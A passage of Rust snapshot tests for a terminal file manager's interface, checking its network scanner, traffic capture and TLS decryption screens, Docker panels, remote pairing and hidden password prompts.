            Effect::Listen { id, .. } => Some(id),
            _ => None,
        })
        .context("Enter starts listening")?;
    borg_core::update(&mut stage.state, Msg::Listen { id, event: ListenEvent::Started }, now);
    let later = now + Duration::from_secs(20);
    let at = borg_testkit::network::NEIGHBORS_READ_AT;
    borg_core::update(
        &mut stage.state,
        Msg::Listen { id, event: ListenEvent::Heard { heard: heard_at_home(), at } },
        later,
    );
    let buffer = stage.render(later)?;
    ensure_text(&buffer, "en0 · Wi-Fi · 192.0.2.20/24 · core-sw · ge-0/0/7")?;
    ensure_text(&buffer, "laserbox.local")?;
    ensure_text(&buffer, "speaker.local")?;
    ensure_text(&buffer, "H Stop listening")?;
    check("network_neighbors_heard", &stage, buffer)?;

    select_neighbor(&mut stage, speaker)?;
    let buffer = stage.render(later)?;
    ensure_text(&buffer, "Living Room Speaker")?;
    ensure_text(&buffer, "airplay, raop")?;
    check("network_neighbor_heard_details", &stage, buffer)?;

    stage.send(key(KeyCode::Esc));
    anyhow::ensure!(!stage.state.network.is_open(), "listening goes on with the screen closed");
    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('j'), KeyModifiers::ALT))).send(key(KeyCode::Char(' ')));
    let buffer = stage.render(later)?;
    ensure_text(&buffer, "Listening")?;
    ensure_text(&buffer, "20 of 60 seconds")?;
    ensure_text(&buffer, "192.0.2.90 speaker.local · mDNS")?;
    check("network_listen_job", &stage, buffer)
}

/// O on a host scanned twice shows its newest scan with ← to the earlier one, Ctrl-S there asks
/// where to save that scan and in which format, and Ctrl-S on the Neighbors page does the same for
/// every host.
#[test]
fn network_saves_a_scan_or_the_neighbors_page_as_a_report() -> Result<()> {
    use borg_core::{Effect, Ending, PortScanEvent, PortScanResult};
    let storage_box: std::net::IpAddr = "192.0.2.60".parse()?;
    let mut stage = stage(GridSize { cols: 132, rows: 34 }, Motion::STILL)?;
    let now = borg_testkit::network::open(&mut stage)?;
    stage.send(key(KeyCode::Char('5')));
    select_neighbor(&mut stage, storage_box)?;
    for (open, closed) in [(vec![22], 719), (vec![22, 80, 445], 717)] {
        stage.send(key(KeyCode::Char('p'))).send(key(KeyCode::Enter));
        let effects = borg_core::update(&mut stage.state, key(KeyCode::Enter), now);
        let id = effects
            .into_iter()
            .find_map(|effect| match effect {
                Effect::ScanPorts { id, .. } => Some(id),
                _ => None,
            })
            .context("Yes starts the scan")?;
        let result = PortScanResult { open, closed, filtered: 0, not_scanned: Vec::new(), ending: Ending::Done };
        let at = borg_testkit::network::NEIGHBORS_READ_AT;
        stage.send(Msg::PortScan { id, event: PortScanEvent::Finished { result, at } });
    }

    stage.send(key(KeyCode::Char('o')));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "Scan 1 of 2, newest first.")?;
    ensure_text(&buffer, "Other scans")?;
    check("network_port_scan_history", &stage, buffer)?;

    stage.send(ctrl('s'));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "Save report")?;
    ensure_text(&buffer, "projects/borg/port-scan-192.0.2.60-2026-01-15.md")?;
    ensure_text(&buffer, "Text with tables")?;
    check("network_port_scan_save", &stage, buffer)?;

    stage.send(key(KeyCode::Esc)).send(key(KeyCode::Esc));
    anyhow::ensure!(stage.state.overlay.is_none(), "Esc goes back to the scan, then closes it");
    stage.send(ctrl('s')).send(key(KeyCode::Tab)).send(key(KeyCode::Left));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "neighbors-")?;
    ensure_text(&buffer, "One row per host")?;
    check("network_neighbors_save", &stage, buffer)
}

/// R on the browser's row asks what to capture; the capture opens in the traffic viewer on
/// the browser, where Enter goes from the process to its connections, whose bytes ] steps
/// through by turn and F3 shows as hex rows, and on to one connection's packets, and Esc comes
/// back the same way to every process and the hosts.
#[test]
fn network_captures_traffic_and_shows_it_by_process_host_connection_and_packet() -> Result<()> {
    use borg_core::{Capture, Effect, TrafficPage};
    let mut stage = stage(GridSize { cols: 132, rows: 34 }, Motion::STILL)?;
    let now = borg_testkit::network::open(&mut stage)?;
    stage.send(key(KeyCode::Char('2'))).send(key(KeyCode::Char('r')));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "All traffic, shown for browser · PID 8239")?;
    check("network_capture_dialog", &stage, buffer)?;

    let effects = borg_core::update(&mut stage.state, key(KeyCode::Enter), now);
    let Some(Effect::Capture { id, request }) = effects.into_iter().next() else { panic!("Enter starts the capture") };
    assert_eq!((request.interface.as_str(), request.filter.as_str()), ("en0", ""), "all of the busiest interface");
    stage.send(Msg::CaptureProgress { id, progress: CaptureProgress { bytes: 52_400, packets: 61, room: None } });
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "Capturing on en0 · 61 packets")?;
    ensure_text(&buffer, "R Stop capture")?;

    let capture = Capture::read(&borg_testkit::capture::bytes()).map_err(|error| anyhow::anyhow!(error.describe()))?;
    let path = PathBuf::from("/home/me/projects/borg/capture-20260101-120000.pcap");
    stage.send(Msg::CaptureDone { id, result: Ok((path, capture)) });
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "pid:8239")?;
    ensure_text(&buffer, "cdn.example.net:443")?;
    check("traffic_processes", &stage, buffer)?;

    stage.send(key(KeyCode::Enter));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "Stream · ")?;
    ensure_text(&buffer, "→ Sent ")?;
    check("traffic_connections", &stage, buffer)?;

    stage.send(key(KeyCode::Tab)).send(key(KeyCode::Char(']')));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "← Received ")?;
    ensure_text(&buffer, "[ ] Turn")?;
    check("traffic_stream_turn", &stage, buffer)?;

    stage.send(key(KeyCode::F(3)));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "h text")?;
    check("traffic_stream_viewer", &stage, buffer)?;
    stage.send(key(KeyCode::Esc));
    assert!(stage.state.viewer.is_none(), "Esc goes back to the stream");

    stage
        .send(key(KeyCode::Tab))
        .send(key(KeyCode::Enter))
        .send(key(KeyCode::Down))
        .send(key(KeyCode::Down))
        .send(key(KeyCode::Down));
    stage.send(key(KeyCode::Tab));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "ClientHello · cdn.example.net")?;
    check("traffic_packet", &stage, buffer)?;

    stage.send(key(KeyCode::Esc)).send(key(KeyCode::Esc)).send(key(KeyCode::Esc));
    let view = stage.state.network.viewer.as_deref().context("the viewer stays open")?;
    assert_eq!((view.page, view.filter.as_str()), (TrafficPage::Processes, "pid:8239"), "back to the browser");
    stage.send(key(KeyCode::Esc)).send(key(KeyCode::Char('2')));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "api.example.com")?;
    check("traffic_hosts", &stage, buffer)?;

    stage.send(key(KeyCode::Esc));
    assert!(stage.state.network.viewer.is_none() && stage.state.network.is_open(), "Esc goes back to the live screen");
    Ok(())
}

/// A capture that holds the TLS keys of its connections opens decrypted: the connection's
/// stream shows the request and the answer the records carried, and marks the record no key
/// opens.
#[test]
fn traffic_shows_a_tls_connection_decrypted_with_its_keys() -> Result<()> {
    use borg_core::Capture;
    let mut stage = stage(GridSize { cols: 132, rows: 58 }, Motion::STILL)?;
    let now = borg_testkit::network::open(&mut stage)?;
    let capture =
        Capture::read(&borg_testkit::capture::decryptable()).map_err(|error| anyhow::anyhow!(error.describe()))?;
    let path = PathBuf::from("/home/me/projects/borg/capture-20260101-120000.pcapng");
    stage.send(Msg::CaptureOpened { path, result: Ok(capture) }).send(key(KeyCode::Char('3')));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, " · decrypted")?;
    ensure_text(&buffer, "GET /api")?;
    ensure_text(&buffer, "HTTP/1.1")?;
    ensure_text(&buffer, " · still encrypted")?;
    check("traffic_decrypted_stream", &stage, buffer)
}

/// Where Borg can ask the system for an administrator, the capture dialog offers **Run as**. A
/// capture refused as the user asks to run as administrator; yes waits for the system's
/// password dialog, and the pcapng it saves names each packet's process, even a process that
/// ended before the screen saw it.
#[test]
fn network_captures_as_administrator_and_names_every_packets_process() -> Result<()> {
    use borg_core::{Capture, CaptureAccess, CaptureFailure, Effect, Overlay};
    let mut stage = stage(GridSize { cols: 132, rows: 34 }, Motion::STILL)?;
    let now = borg_testkit::network::open(&mut stage)?;
    stage.state.network.access = CaptureAccess { administrator: false, elevate: true, tags: true };
    stage.send(key(KeyCode::Char('2'))).send(key(KeyCode::Char('r'))).send(key(KeyCode::End));
    stage.send(key(KeyCode::Right));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "Administrator, with each packet's process")?;
    ensure_text(&buffer, "Saved as a .pcapng file")?;
    check("network_capture_dialog_run_as", &stage, buffer)?;

    stage.send(key(KeyCode::Left));
    let effects = borg_core::update(&mut stage.state, key(KeyCode::Enter), now);
    let Some(Effect::Capture { id, request }) = effects.into_iter().next() else { panic!("Enter starts the capture") };
    assert!(!request.administrator, "the first capture runs as the user");
    stage.send(Msg::CaptureDone { id, result: Err(CaptureFailure::Denied) });
    let Some(Overlay::Confirm(_)) = &stage.state.overlay else { panic!("a refusal asks to run as administrator") };
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "Capture as administrator")?;
    check("network_capture_admin_question", &stage, buffer)?;

    let effects = borg_core::update(&mut stage.state, key(KeyCode::Enter), now);
    let Some(Effect::Capture { id, request }) = effects.into_iter().next() else { panic!("yes captures again") };
    assert!(request.administrator && request.processes, "as administrator, with each packet's process");
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "Waiting for your password to capture on en0")?;
    check("network_capture_waiting", &stage, buffer)?;

    let capture = Capture::read(&borg_testkit::capture::tagged()).map_err(|error| anyhow::anyhow!(error.describe()))?;
    let path = PathBuf::from("/home/me/projects/borg/capture-20260101-120000.pcapng");
    stage.send(Msg::CaptureDone { id, result: Ok((path, capture)) });
    stage.send(key(KeyCode::Esc)).send(key(KeyCode::End));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, &format!("updater · PID {}", borg_testkit::capture::UPDATER))?;
    check("traffic_tagged_processes", &stage, buffer)?;
    Ok(())
}

/// A capture that keeps TLS keys sets `SSLKEYLOGFILE` at Borg's shell prompt, says so while it
/// records, and offers the line for programs started in another terminal.
#[test]
fn network_records_tls_keys_through_borgs_shell() -> Result<()> {
    use borg_core::{CaptureField, Effect, Overlay, TlsKeys, View};
    use borg_term::ShellSignal;
    let mut stage = stage(GridSize { cols: 132, rows: 34 }, Motion::STILL)?;
    let now = borg_testkit::network::open(&mut stage)?;
    stage.state.shell.integrated = true;
    stage.send(key(KeyCode::Char('2'))).send(key(KeyCode::Char('r')));
    while !matches!(&stage.state.overlay, Some(Overlay::Capture(dialog)) if dialog.selected() == CaptureField::TlsKeys)
    {
        stage.send(key(KeyCode::Down));
    }
    stage.send(key(KeyCode::Right));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "TLS keys   ‹ Set SSLKEYLOGFILE in Borg's shell ›")?;
    check("network_capture_dialog_tls_keys", &stage, buffer)?;

    let effects = borg_core::update(&mut stage.state, key(KeyCode::Enter), now);
    let Some(Effect::Capture { id, request }) = effects.into_iter().next() else { panic!("Enter starts the capture") };
    assert_eq!(request.tls_keys, TlsKeys::Shell);
    let key_log = PathBuf::from("/home/me/projects/borg/capture-20260101-120000.keylog");
    let effects = borg_core::update(&mut stage.state, Msg::CaptureKeys { id, path: key_log, proxy: None }, now);
    let export = b"export SSLKEYLOGFILE='/home/me/projects/borg/capture-20260101-120000.keylog'\r".to_vec();
    assert!(effects.contains(&Effect::Write(export)), "the line is typed at the prompt: {effects:?}");
    assert_eq!(stage.state.view, View::Shell, "where it shows");
    stage.send(Msg::Signal(ShellSignal::CommandEnd { exit: Some(0) }));
    stage.send(Msg::CaptureProgress { id, progress: CaptureProgress { bytes: 52_400, packets: 61, room: None } });
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "61 packets · 51K · 5 s left · TLS keys")?;
    ensure_text(&buffer, "L Copy SSLKEYLOGFILE")?;
    check("network_capture_tls_keys", &stage, buffer)?;
    Ok(())
}

/// A capture through Borg's proxy names the CA that signs for it in the dialog, points HTTPS at
/// the proxy in Borg's shell, and says where the proxy listens while it records.
#[test]
fn network_records_https_through_borgs_proxy() -> Result<()> {
    use borg_core::{Authority, CaptureField, Effect, Overlay, ProxyEndpoint, TlsKeys};
    use borg_term::ShellSignal;
    let mut stage = stage(GridSize { cols: 132, rows: 34 }, Motion::STILL)?;
    let now = borg_testkit::network::open(&mut stage)?;
    stage.state.shell.integrated = true;
    let folder = PathBuf::from("/home/me/.local/share/mkcert");
    stage.state.network.authority = Authority::Folder(folder.clone());
    stage.send(key(KeyCode::Char('2'))).send(key(KeyCode::Char('r')));
    while !matches!(&stage.state.overlay, Some(Overlay::Capture(dialog)) if dialog.selected() == CaptureField::TlsKeys)
    {
        stage.send(key(KeyCode::Down));
    }
    stage.send(key(KeyCode::Right)).send(key(KeyCode::Right));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "‹ Proxy HTTPS through Borg with the CA in /home/me/.local/share/mkcert ›")?;
    check("network_capture_dialog_proxy", &stage, buffer)?;

    let effects = borg_core::update(&mut stage.state, key(KeyCode::Enter), now);
    let Some(Effect::Capture { id, request }) = effects.into_iter().next() else { panic!("Enter starts the capture") };
    assert_eq!(request.tls_keys, TlsKeys::Proxy(Authority::Folder(folder)));
    let key_log = PathBuf::from("/home/me/projects/borg/capture-20260101-120000.keylog");
    let proxy = ProxyEndpoint {
        address: "127.0.0.1:54321".parse()?,
        trust: PathBuf::from("/run/user/1000/borg/trust-4242-1.pem"),
    };
    let effects = borg_core::update(&mut stage.state, Msg::CaptureKeys { id, path: key_log, proxy: Some(proxy) }, now);
    let typed = |effect: &Effect| matches!(effect, Effect::Write(line) if line.starts_with(b"export HTTPS_PROXY='http://127.0.0.1:54321' "));
    assert!(effects.iter().any(typed), "the line is typed at the prompt: {effects:?}");
    stage.send(Msg::Signal(ShellSignal::CommandEnd { exit: Some(0) }));
    stage.send(Msg::CaptureProgress { id, progress: CaptureProgress { bytes: 52_400, packets: 61, room: None } });
    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('w'), KeyModifiers::ALT)));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "61 packets · 51K · 5 s left · Proxy on 127.0.0.1:54321")?;
    ensure_text(&buffer, "L Copy proxy settings")?;
    check("network_capture_proxy", &stage, buffer)?;
    Ok(())
}

/// A capture that runs until it is stopped says in the footer when a limit stops it at its
/// rate so far, and the stream of a connection it kept only the start of says how much it left
/// out.
#[test]
fn network_capture_tells_when_a_limit_stops_it_and_what_it_left_out() -> Result<()> {
    use borg_core::{Capture, ConnectionBudget, Effect};
    const MIB: u64 = 1024 * 1024;
    const KEPT: u64 = 200;
    let mut stage = stage(GridSize { cols: 132, rows: 34 }, Motion::STILL)?;
    let now = borg_testkit::network::open(&mut stage)?;
    stage.send(key(KeyCode::Char('r'))).send(key(KeyCode::Down)).send(key(KeyCode::Down)).send(key(KeyCode::Left));
    let effects = borg_core::update(&mut stage.state, key(KeyCode::Enter), now);
    let Some(Effect::Capture { id, request }) = effects.into_iter().next() else { panic!("Enter starts the capture") };
    assert_eq!((request.seconds, request.keep), (None, Keep::ConnectionStart));
    let progress = CaptureProgress { bytes: 64 * MIB, packets: 40_000, room: Some(8 * 1024 * MIB) };
    stage.send(Msg::CaptureProgress { id, progress });
    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('w'), KeyModifiers::ALT)));
    let buffer = stage.render(now + Duration::from_secs(10))?;
    ensure_text(&buffer, "40000 packets · 64M · about 30 s to 256 MiB")?;
    check("network_capture_limit_ahead", &stage, buffer)?;

    let mut budget = ConnectionBudget::new(KEPT);
    let trimmed = [budget.feed(&borg_testkit::capture::bytes()), budget.rest()].concat();
    let capture = Capture::read(&trimmed).map_err(|error| anyhow::anyhow!(error.describe()))?;
    let path = PathBuf::from("/home/me/projects/borg/capture-20260101-120000.pcap");
    stage.send(Msg::CaptureDone { id, result: Ok((path, capture)) }).send(key(KeyCode::Char('3')));
    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('w'), KeyModifiers::ALT)));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, " left out")?;
    check("traffic_stream_left_out", &stage, buffer)
}

/// A capture without tcpdump offers to install it with the package manager Borg found, and
/// Enter types the command into the shell.
#[test]
fn network_offers_to_install_a_missing_tcpdump() -> Result<()> {
    use borg_core::{CaptureFailure, Effect, Elevation, Installer, PackageManager, View};
    let mut stage = stage(GridSize { cols: 132, rows: 34 }, Motion::STILL)?;
    let now = borg_testkit::network::open(&mut stage)?;
    stage.send(key(KeyCode::Char('r')));
    let effects = borg_core::update(&mut stage.state, key(KeyCode::Enter), now);
    let Some(Effect::Capture { id, .. }) = effects.into_iter().next() else { panic!("Enter starts the capture") };
    let installer = Installer { manager: PackageManager::Apt, elevation: Some(Elevation::Sudo) };
    stage.send(Msg::CaptureDone { id, result: Err(CaptureFailure::Missing(Some(installer))) });
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "sudo apt-get install tcpdump")?;
    check("network_install_tcpdump", &stage, buffer)?;

    let effects = borg_core::update(&mut stage.state, key(KeyCode::Enter), now);
    assert!(effects.contains(&Effect::Write(b"sudo apt-get install tcpdump\r".to_vec())), "Enter types the command");
    assert_eq!(stage.state.view, View::Shell, "and shows the shell");
    Ok(())
}

/// Remote → Background service… asks the app how the service stands. A missing one gets the
/// dialog with the command that installs, enables and starts it, a row for each part, and Enter
/// types it into the shell.
#[test]
fn remote_menu_offers_to_install_the_background_service() -> Result<()> {
    use borg_core::{Action, Effect, MenuCursor, Overlay, Pointer, ServiceCheck, ServiceStatus, View};
    let mut stage = stage(GridSize { cols: 100, rows: 28 }, Motion::STILL)?;
    let now = stage.started;
    let index = borg_core::menus(&stage.state).iter().position(|menu| menu.title == "Remote").unwrap();
    stage.send(Msg::Pointer(Pointer::Menu(index)));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "Background service…")?;
    check("remote_menu", &stage, buffer)?;

    stage.send(key(KeyCode::Up));
    let Some(Overlay::Menu(MenuCursor { item: Some(item), .. })) = stage.state.overlay else {
        panic!("the menu is open")
    };
    let chosen = borg_core::menus(&stage.state)[index].item(item).map(|entry| entry.action);
    assert_eq!(chosen, Some(Action::BackgroundService), "Up wraps to the last entry");
    let effects = borg_core::update(&mut stage.state, key(KeyCode::Enter), now);
    assert!(effects.contains(&Effect::CheckService), "the app is asked: {effects:?}");
    let program = "/usr/local/bin/borg".to_owned();
    stage.send(Msg::Service(ServiceCheck { status: ServiceStatus::Missing, program, root: false }));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "/usr/local/bin/borg service enable &&")?;
    check("service_install", &stage, buffer)?;

    let effects = borg_core::update(&mut stage.state, key(KeyCode::Enter), now);
    let typed = b"/usr/local/bin/borg service install && /usr/local/bin/borg service enable && \
/usr/local/bin/borg service start\r";
    assert!(effects.contains(&Effect::Write(typed.to_vec())), "Enter types the command: {effects:?}");
    assert_eq!(stage.state.view, View::Shell, "and shows the shell");
    Ok(())
}

/// A newer release found by the daily check waits until the keyboard rests, then the dialog
/// offers `borg update`, and a click on S in its bottom line skips the version.
#[test]
fn a_newer_release_is_offered_once_the_keyboard_rests() -> Result<()> {
    use borg_core::{Effect, Overlay, UpdateOffer};
    use crossterm::event::{MouseButton, MouseEvent, MouseEventKind};
    let mut stage = stage(GridSize { cols: 100, rows: 28 }, Motion::STILL)?;
    let start = stage.started;
    let offer = UpdateOffer {
        version: "0.11.0".into(),
        current: "0.10.0".into(),
        program: "/usr/local/bin/borg".into(),
        manager: None,
    };
    stage.send(Msg::UpdateAvailable(offer.clone()));
    assert_eq!(stage.state.overlay, None, "it waits for a pause");
    let later = stage.state.wake_at().unwrap();
    borg_core::update(&mut stage.state, Msg::Tick, later);
    assert_eq!(stage.state.overlay, Some(Overlay::Update(offer)));
    let buffer = stage.render(later)?;
    ensure_text(&buffer, "/usr/local/bin/borg update")?;
    check("update_offer", &stage, buffer.clone())?;

    let screen = Snapshot::from_buffer(buffer, &stage.palette, None);
    let (column, row) = screen.find("S Skip version").unwrap();
    let click =
        MouseEvent { kind: MouseEventKind::Down(MouseButton::Left), column, row, modifiers: KeyModifiers::NONE };
    let msg = borg_ui::mouse_input(&stage.state, click, false, start).unwrap();
    let effects = borg_core::update(&mut stage.state, msg, later);
    assert_eq!(effects, [Effect::SkipUpdate("0.11.0".into())]);
    assert_eq!(stage.state.overlay, None);
    Ok(())
}

/// Remote → Remote log… opens the log with no agent connected: what agents did before Borg
/// started again, each entry with its date.
#[test]
fn remote_log_shows_what_agents_did_before_borg_started_again() -> Result<()> {
    use borg_core::{Action, MenuCursor, Overlay, Pointer};
    let mut stage = stage(GridSize { cols: 100, rows: 28 }, Motion::STILL)?;
    let now = stage.started;
    stage.state.agent.restore_log(vec![
        "2026-11-08 23:10:04  an agent connected".into(),
        "2026-11-08 23:10:09  ran in ~/srv/shop\n$ make test\n[exit 0]".into(),
        "2026-11-08 23:12:41  declined editing ~/srv/shop/.env".into(),
        "2026-11-08 23:13:02  an agent disconnected".into(),
    ]);
    assert!(!stage.state.agent.connected());
    let index = borg_core::menus(&stage.state).iter().position(|menu| menu.title == "Remote").unwrap();
    stage.send(Msg::Pointer(Pointer::Menu(index)));
    stage.send(key(KeyCode::Up));
    stage.send(key(KeyCode::Up));
    let Some(Overlay::Menu(MenuCursor { item: Some(item), .. })) = stage.state.overlay else {
        panic!("the menu is open")
    };
    let chosen = borg_core::menus(&stage.state)[index].item(item).map(|entry| entry.action);
    assert_eq!(chosen, Some(Action::AgentLog), "the entry above Background service…");
    stage.send(key(KeyCode::Enter));
    assert_eq!(stage.state.overlay, Some(Overlay::AgentLog { scroll: None }));
    let buffer = stage.render(now)?;
    ensure_text(&buffer, "2026-11-08 23:12:41  declined editing ~/srv/shop/.env")?;
    check("agent_log_restored", &stage, buffer)
}

/// Docker → Files: the list's panel shows the container's filesystem, named in its title,
/// beside the host folder in the other panel.
#[test]
fn docker_files_name_the_container_in_the_panel() -> Result<()> {
    use borg_core::{DockerData, DockerRequest};
    use borg_docker::State;
    let mut stage = stage(GridSize { cols: 110, rows: 24 }, Motion::STILL)?;
    // With the command line kept on the host, the prompt shows it is the host's.
    stage.state.settings.preferences.docker_console = false;
    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('c'), KeyModifiers::ALT)));
    let Some((id, DockerRequest::List)) = stage.state.docker.pending.clone() else {
        panic!("opening lists containers")
    };
    let web = container("a1", Some("shop"), "web", State::Running, "Up 3 hours");
    stage.send(Msg::Docker { id, result: Ok(DockerData::Listed { context: None, containers: vec![web] }) });
    let effects = borg_core::update(&mut stage.state, key(KeyCode::Down), stage.started);
    assert!(effects.iter().all(|e| !matches!(e, borg_core::Effect::List { .. })));
    let effects = borg_core::update(&mut stage.state, key(KeyCode::Char('f')), stage.started);
    let Some(borg_core::Effect::List { side, generation, dir }) = effects.into_iter().next() else {
        panic!("Files lists the container's root")
    };
    assert_eq!(dir, PathBuf::from("/"));
    let folder = |name: &str| Entry {
        source: Some(PathBuf::from("/").join(name)),
        ..entry(name, EntryKind::Dir, 4096, RECENT, false)
    };
    let entries = vec![
        folder("etc"),
        folder("usr"),
        folder("var"),
        entry("docker-entrypoint.sh", EntryKind::File, 1620, RECENT, true),
    ];
    stage.send(Msg::Batch { side, generation, entries }).send(Msg::Listed { side, generation, error: None });
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "▣ shop-web-1")?;
    ensure_text(&buffer, "Alt-C Docker")?;
    check("docker_files", &stage, buffer)
}

/// E opens a shell in the details panel: the Shell tab shows it, the list marks the
/// container, and the key bar says where keys go.
#[test]
fn docker_shell_runs_in_the_details_panel() -> Result<()> {
    use borg_core::{DockerData, DockerRequest};
    use borg_docker::State;
    let mut stage = stage(GridSize { cols: 110, rows: 24 }, Motion::STILL)?;
    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('c'), KeyModifiers::ALT)));
    let Some((id, DockerRequest::List)) = stage.state.docker.pending.clone() else {
        panic!("opening lists containers")
    };
    let containers = vec![
        container("a1", Some("shop"), "web", State::Running, "Up 3 hours"),
        container("a2", Some("shop"), "db", State::Running, "Up 3 hours"),
    ];
    stage.send(Msg::Docker { id, result: Ok(DockerData::Listed { context: None, containers }) });
    stage.send(key(KeyCode::Down)).send(key(KeyCode::Down)).send(key(KeyCode::Char('e')));
    assert!(stage.state.docker.typing());
    let side = stage.state.docker.side.unwrap().other();
    let area = borg_core::shell_rect(stage.state.layout(stage.started).panels[side.index()]);
    let mut shell = borg_term::Emulator::new(GridSize { cols: area.width, rows: area.height }, 100);
    shell.feed(b"root@3f2a9c:/usr/share/nginx/html# ls\r\n50x.html  index.html\r\nroot@3f2a9c:/usr/share/nginx/html# ");
    stage.docker_shell = Some(shell);
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "index.html")?;
    ensure_text(&buffer, "2 Shell ●")?;
    ensure_text(&buffer, "web ›_")?;
    check("docker_shell", &stage, buffer)
}

#[test]
fn remote_access_shows_the_pairing_link_and_takes_a_relay() -> Result<()> {
    let mut stage = stage(GridSize { cols: 90, rows: 34 }, Motion::STILL)?;
    stage.state.agent.connect = borg_core::ConnectInfo {
        name: "borg-web1".into(),
        program: "/home/deploy/.local/bin/borg".into(),
        ssh: Some("deploy@203.0.113.9".into()),
        relay: "wss://relay.example.com".into(),
    };
    stage.state.agent.computers = vec!["me@laptop".into()];
    stage.send(key(KeyCode::F(1))).send(key(KeyCode::Char('c')));
    let link = format!("borg://relay.example.com/{}#{}", "ab".repeat(32), "cd".repeat(16));
    stage.send(Msg::Agent(borg_core::AgentEvent::Pairing(Ok(link))));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Relay: wss://relay.example.com")?;
    check("remote_access", &stage, buffer)?;
    // A relay typed over the saved one: Enter saves it.
    for _ in 0.."relay.example.com".len() {
        stage.send(key(KeyCode::Backspace));
    }
    chars("relay.example.org").for_each(|msg| {
        stage.send(msg);
    });
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Enter saves the relay")?;
    check("remote_access_new_relay", &stage, buffer)
}

#[test]
fn pairing_with_a_pre_quantum_computer_says_so_under_the_code() -> Result<()> {
    use borg_core::AgentEvent;
    let mut stage = stage(SIZE, Motion::STILL)?;
    let code = borg_link::PairingCode::of(&[0x04, 0x20, 0xc4, 0x14, 0x61, 0x8b, 0, 0]);
    let ask = borg_core::pair_ask("me@laptop", &code.rows(true), true);
    stage.send(Msg::Agent(AgentEvent::Ask { id: 1, ask }));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "shows this code")?;
    ensure_text(&buffer, "Pre-quantum:")?;
    check("pairing_code_pre_quantum", &stage, buffer)
}

#[test]
fn pairing_asks_with_the_code_both_ends_show() -> Result<()> {
    use borg_core::AgentEvent;
    let mut stage = stage(SIZE, Motion::STILL)?;
    let code = borg_link::PairingCode::of(&[0x04, 0x20, 0xc4, 0x14, 0x61, 0x8b, 0, 0]);
    let ask = borg_core::pair_ask("me@laptop", &code.rows(true), false);
    stage.send(Msg::Agent(AgentEvent::Ask { id: 1, ask }));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "shows this code")?;
    check("pairing_code", &stage, buffer)
}

#[test]
fn a_locked_computer_key_asks_for_its_password_without_showing_it() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    stage.send(Msg::ComputerKeyLocked { wrong: false });
    for msg in chars("rain cobalt") {
        stage.send(msg);
    }
    let buffer = stage.render(stage.started + PASSWORD_SETTLED)?;
    ensure_text(&buffer, "Unlock key")?;
    anyhow::ensure!(!describe(&buffer).contains("cobalt"), "the password must stay hidden");
    check("computer_key_password", &stage, buffer)
}

#[test]
fn an_encrypted_file_asks_for_its_password_without_showing_it() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    let path = PathBuf::from("/home/me/projects/borg/notes.md.age");
    stage.state.opening = Some(path.clone());
    let then = borg_core::Then::View;
    stage.send(Msg::Sealed(borg_core::SealedFile { path, format: borg_crypt::sealed::Format::Age, then }));
    for msg in chars("rain cobalt") {
        stage.send(msg);
    }
    let buffer = stage.render(stage.started + PASSWORD_SETTLED)?;
    ensure_text(&buffer, "Encrypted file")?;
    ensure_text(&buffer, "notes.md.age, encrypted with age")?;
    anyhow::ensure!(!describe(&buffer).contains("cobalt"), "the password must stay hidden");
    check("encrypted_file_password", &stage, buffer)
}

const VAULT: &str = "/home/me/projects/borg/Papers";
const VAULT_ROOT: &str = "/run/user/1000/borg-commander/vaults/Papers";

fn vault_found(stage: &mut Stage) {
    let generation = stage.state.panel(borg_core::Side::Left).generation();
    stage.send(Msg::VaultFound { side: borg_core::Side::Left, generation, cipher: VAULT.into(), open: None });
}

#[test]
fn a_locked_vault_asks_for_its_password_without_showing_it() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    vault_found(&mut stage);
    for msg in chars("rain cobalt") {
        stage.send(msg);
    }
    let buffer = stage.render(stage.started + PASSWORD_SETTLED)?;
    ensure_text(&buffer, "Vault")?;
    ensure_text(&buffer, "Papers")?;
    anyhow::ensure!(!describe(&buffer).contains("cobalt"), "the password must stay hidden");
    check("vault_password", &stage, buffer)
}

const RECOVERY_KEY: &str = "0a1b2c3d-4e5f6a7b-8c9d0e1f-2a3b4c5d-6e7f8a9b-0c1d2e3f-4a5b6c7d-8e9f0a1b";
const RECOVERY_KEY_LAST: &str = "8e9f0a1b";

fn recovery_key_shown(size: GridSize) -> Result<Stage> {
    let mut stage = stage(size, Motion::STILL)?;
    let vault = borg_core::VaultMount { cipher: VAULT.into(), root: VAULT_ROOT.into() };
    let key = borg_core::Password::new(RECOVERY_KEY);
